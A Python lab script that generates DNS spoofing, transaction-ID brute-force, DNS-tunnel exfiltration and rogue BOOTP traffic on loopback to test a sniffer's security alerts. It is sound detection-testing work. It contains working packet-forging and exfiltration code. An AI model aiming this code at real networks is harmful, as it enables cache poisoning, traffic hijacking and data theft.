#!/usr/bin/env python3
"""Attack traffic for the Meridian loopback lab, to show Mini-Wireshark's
security Expert Info catching it.

Loopback only: every address is checked to be in 127.0.0.0/8 before
anything is sent. Uses only the Python standard library.

In this lab the Mini-Wireshark tap port (UDP 9999) stands in for the wire:
every lab node mirrors each datagram it sends there. The "attacker" here does
the same with its forged packets, so the sniffer sees what a sensor on the
LAN would see.

Scenarios (run the lab first: run_demo.ps1, or the servers by hand):

  race        Victim asks the lab DNS server for web.lab.local; the attacker
              answers first with the same transaction ID and a fake address
              (an on-path attacker that saw the query). The real answer then
              arrives -> "Conflicting DNS response" on both frames.
  unsolicited A forged answer nobody asked for -> "matches no query seen".
  bruteforce  40 forged answers with guessed IDs at one client port
              (off-path, Kaminsky-style) -> "possible transaction-ID brute force".
  tunnel      Exfiltrates a string as base32 labels under a nonexistent domain
              through the real lab DNS server -> "Suspicious DNS name" on the
              queries and an "NXDOMAIN burst" on the replies.
  rogue-bootp A victim BOOTP request answered by the real server and by a
              rogue one handing out itself as DNS -> "possible rogue
              BOOTP/DHCP server".
  all         Every scenario above, in order.

Then filter Mini-Wireshark with:  security
"""

import argparse
import base64
import ipaddress
import os
import random
import socket
import struct
import sys
import time

TAP_MAGIC = 0x54415031  # "TAP1", see TapEnvelope in include/protocol_headers.hpp
HINT_BOOTP, HINT_DNS = 1, 2
BOOTP_MAGIC_COOKIE = 0x63825363

VICTIM_IP = "192.168.10.105"      # logical lab addresses shown in the sniffer
LAB_DNS_IP = "192.168.10.2"
LAB_BOOTP_IP = "192.168.10.1"
ROGUE_IP = "192.168.10.66"
ATTACKER_MAC = bytes.fromhex("02000000bad1")
VICTIM_MAC = bytes.fromhex("001a2b3c4d99")


def require_loopback(host):
    if not ipaddress.ip_address(host).is_loopback:
        sys.exit(f"refusing to send to {host}: this lab tool only talks to loopback (127.0.0.0/8)")
    return host


# --------------------------------------------------------------------------
# Wire formats
# --------------------------------------------------------------------------
def dns_name(name):
    out = b""
    for label in name.strip(".").split("."):
        raw = label.encode()
        if len(raw) > 63:
            raise ValueError("label > 63 bytes")
        out += bytes([len(raw)]) + raw
    return out + b"\x00"


def dns_query(qid, name, qtype=1):
    return struct.pack("!HHHHHH", qid, 0x0100, 1, 0, 0, 0) + dns_name(name) + struct.pack("!HH", qtype, 1)


def dns_answer(qid, name, ip, ttl=3600):
    hdr = struct.pack("!HHHHHH", qid, 0x8180, 1, 1, 0, 0)
    question = dns_name(name) + struct.pack("!HH", 1, 1)
    answer = struct.pack("!HHHIH", 0xC00C, 1, 1, ttl, 4) + socket.inet_aton(ip)
    return hdr + question + answer


def parse_dns_id(data):
    return struct.unpack("!H", data[:2])[0] if len(data) >= 2 else None


def bootp_packet(op, xid, mac, yiaddr="0.0.0.0", siaddr="0.0.0.0", dns=None, sname=""):
    pkt = struct.pack("!BBBBIHH", op, 1, 6, 0, xid, 0, 0)
    pkt += socket.inet_aton("0.0.0.0") + socket.inet_aton(yiaddr)
    pkt += socket.inet_aton(siaddr) + socket.inet_aton("0.0.0.0")
    pkt += mac + b"\x00" * 10
    pkt += sname.encode().ljust(64, b"\x00") + b"\x00" * 128
    opts = struct.pack("!I", BOOTP_MAGIC_COOKIE)
    if dns:
        opts += bytes([1, 4]) + socket.inet_aton("255.255.255.0")
        opts += bytes([3, 4]) + socket.inet_aton(siaddr)
        opts += bytes([6, 4]) + socket.inet_aton(dns)
    opts += b"\xff"
    return pkt + opts.ljust(64, b"\x00")


class Tap:
    """Mirrors datagrams to Mini-Wireshark the way TapMirror does in C++."""

    def __init__(self, host, port):
        self.addr = (require_loopback(host), port)
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

    def emit(self, src_ip, sport, dst_ip, dport, hint, payload,
             src_mac=ATTACKER_MAC, dst_mac=b"\xff" * 6):
        ts = int(time.time() * 1_000_000)
        env = struct.pack("!IIIIIHHB", TAP_MAGIC, ts >> 32, ts & 0xFFFFFFFF,
                          int(ipaddress.ip_address(src_ip)), int(ipaddress.ip_address(dst_ip)),
                          sport, dport, hint)
        env += src_mac + dst_mac + struct.pack("!H", len(payload)) + payload
        self.sock.sendto(env, self.addr)


def udp_socket(timeout=1.0):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.bind(("127.0.0.1", 0))
    s.settimeout(timeout)
    return s


# --------------------------------------------------------------------------
# Scenarios
# --------------------------------------------------------------------------
def scenario_race(args, tap):
    """On-path attacker wins the race with a forged answer (same ID)."""
    name, fake_ip = args.name, args.fake_ip
    victim = udp_socket()
    vport = victim.getsockname()[1]
    qid = random.randrange(0x10000)
    query = dns_query(qid, name)

    tap.emit(VICTIM_IP, vport, LAB_DNS_IP, args.dns_port, HINT_DNS, query, src_mac=VICTIM_MAC)
    # The attacker saw the query on the wire, so it knows the ID and port.
    forged = dns_answer(qid, name, fake_ip)
    tap.emit(LAB_DNS_IP, args.dns_port, VICTIM_IP, vport, HINT_DNS, forged)
    victim.sendto(forged, ("127.0.0.1", vport))           # lands in the victim's socket first
    victim.sendto(query, (args.dns_host, args.dns_port))  # the real server answers after

    got = []
    try:
        while len(got) < 2:
            data, src = victim.recvfrom(4096)
            got.append((data, src))
    except socket.timeout:
        pass
    print(f"[race] query id=0x{qid:04x} for {name}: forged {name} -> {fake_ip} raced the real server")
    for data, src in got:
        ip = socket.inet_ntoa(data[-4:]) if len(data) >= 16 else "?"
        tag = "FORGED" if src[1] == vport else "real"
        print(f"         victim received {tag:6s} answer {ip} from 127.0.0.1:{src[1]}")
    if len(got) < 2:
        print("         (no real answer: is the lab DNS server running on "
              f"{args.dns_host}:{args.dns_port}? Mini-Wireshark will show it as unsolicited instead)")
    print("         note: a resolver that checks the source port (Meridian's DnsClient now does) would drop\n"
          "         this forgery; a real off-path attacker spoofs the server's address with raw sockets.")


def scenario_unsolicited(args, tap):
    qid = random.randrange(0x10000)
    tap.emit(LAB_DNS_IP, args.dns_port, VICTIM_IP, 40555, HINT_DNS, dns_answer(qid, args.name, args.fake_ip))
    print(f"[unsolicited] forged answer {args.name} -> {args.fake_ip} (id=0x{qid:04x}) with no query")


def scenario_bruteforce(args, tap):
    victim_port = 40777
    victim = udp_socket()
    vport = victim.getsockname()[1]
    real_id = random.randrange(0x10000)
    tap.emit(VICTIM_IP, victim_port, LAB_DNS_IP, args.dns_port, HINT_DNS,
             dns_query(real_id, args.name), src_mac=VICTIM_MAC)
    for _ in range(args.guesses):
        guess = random.randrange(0x10000)
        forged = dns_answer(guess, args.name, args.fake_ip)
        tap.emit(LAB_DNS_IP, args.dns_port, VICTIM_IP, victim_port, HINT_DNS, forged)
        victim.sendto(forged, ("127.0.0.1", vport))  # stays on the attacker's own socket
        time.sleep(0.005)
    print(f"[bruteforce] {args.guesses} forged answers with guessed IDs at {VICTIM_IP}:{victim_port} "
          f"(real id 0x{real_id:04x}, odds per guess 1/65536)")


def scenario_tunnel(args, tap):
    secret = args.secret.encode()
    chunks = base64.b32encode(secret).decode().rstrip("=").lower()
    labels = [chunks[i:i + 40] for i in range(0, len(chunks), 40)]
    client = udp_socket(0.5)
    cport = client.getsockname()[1]
    answered = 0
    for seq in range(args.queries):
        label = labels[seq % len(labels)]
        name = f"{label}.{seq:02d}.x.exfil-lab.example"
        qid = random.randrange(0x10000)
        q = dns_query(qid, name, qtype=16)  # TXT, the usual tunnel record type
        tap.emit(VICTIM_IP, cport, LAB_DNS_IP, args.dns_port, HINT_DNS, q, src_mac=VICTIM_MAC)
        client.sendto(q, (args.dns_host, args.dns_port))  # server replies + mirrors NXDOMAIN itself
        try:
            data, _ = client.recvfrom(4096)
            answered += parse_dns_id(data) == qid
        except socket.timeout:
            pass
    print(f"[tunnel] sent {args.queries} TXT queries carrying '{args.secret}' as base32 labels; "
          f"{answered} answered by the lab server")
    if answered == 0:
        print("         (no answers: start the lab DNS server to also see the NXDOMAIN burst)")


def scenario_rogue_bootp(args, tap):
    xid = random.randrange(1 << 32)
    victim = udp_socket(1.0)
    vport = victim.getsockname()[1]
    req = bootp_packet(1, xid, VICTIM_MAC)
    tap.emit("0.0.0.0", vport, "255.255.255.255", args.bootp_port, HINT_BOOTP, req, src_mac=VICTIM_MAC)
    victim.sendto(req, (args.bootp_host, args.bootp_port))  # the real server answers and mirrors it
    real = None
    try:
        real, _ = victim.recvfrom(4096)
    except socket.timeout:
        pass
    offered = socket.inet_ntoa(real[16:20]) if real else "192.168.10.150"
    rogue = bootp_packet(2, xid, VICTIM_MAC, yiaddr=offered, siaddr=ROGUE_IP, dns=ROGUE_IP, sname="totally-legit")
    tap.emit(ROGUE_IP, args.bootp_port, offered, vport, HINT_BOOTP, rogue, dst_mac=VICTIM_MAC)
    print(f"[rogue-bootp] xid=0x{xid:08x}: real server offered {offered}"
          + ("" if real else " (no real server running: start it to see both offers)")
          + f"; rogue {ROGUE_IP} offered the same address with itself as DNS server")


SCENARIOS = {
    "race": scenario_race,
    "unsolicited": scenario_unsolicited,
    "bruteforce": scenario_bruteforce,
    "tunnel": scenario_tunnel,
    "rogue-bootp": scenario_rogue_bootp,
}


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("scenario", choices=list(SCENARIOS) + ["all"])
    ap.add_argument("--tap-host", default="127.0.0.1")
    ap.add_argument("--tap-port", type=int, default=9999)
    ap.add_argument("--dns-host", default="127.0.0.1")
    ap.add_argument("--dns-port", type=int, default=9053)
    ap.add_argument("--bootp-host", default="127.0.0.1")
    ap.add_argument("--bootp-port", type=int, default=9067)
    ap.add_argument("--name", default="web.lab.local", help="name to forge (race/unsolicited/bruteforce)")
    ap.add_argument("--fake-ip", default="6.6.6.6")
    ap.add_argument("--guesses", type=int, default=40)
    ap.add_argument("--queries", type=int, default=12)
    ap.add_argument("--secret", default="db-password=hunter2;card=4111-1111-1111-1111")
    args = ap.parse_args()
    for host in (args.dns_host, args.bootp_host):
        require_loopback(host)

    tap = Tap(args.tap_host, args.tap_port)
    for name in (list(SCENARIOS) if args.scenario == "all" else [args.scenario]):
        SCENARIOS[name](args, tap)
        time.sleep(0.2)
    print("\nIn Mini-Wireshark, apply the display filter:  security")


if __name__ == "__main__":
    main()
